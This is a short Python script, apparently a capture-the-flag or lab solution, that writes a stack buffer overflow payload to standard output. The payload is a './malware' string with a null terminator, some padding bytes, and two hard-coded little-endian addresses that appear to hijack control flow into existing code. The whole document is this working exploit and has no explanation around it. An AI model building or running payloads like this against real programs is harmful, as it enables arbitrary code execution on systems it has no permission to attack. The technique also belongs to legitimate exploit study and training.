#!/usr/bin/env python3
import sys
payload=b"./malware\x00"+b"A"*6+b"B"*8
payload+=(0x401A6B).to_bytes(8,"little")
payload+=(0x401880).to_bytes(8,"little")
sys.stdout.buffer.write(payload+b"\n")
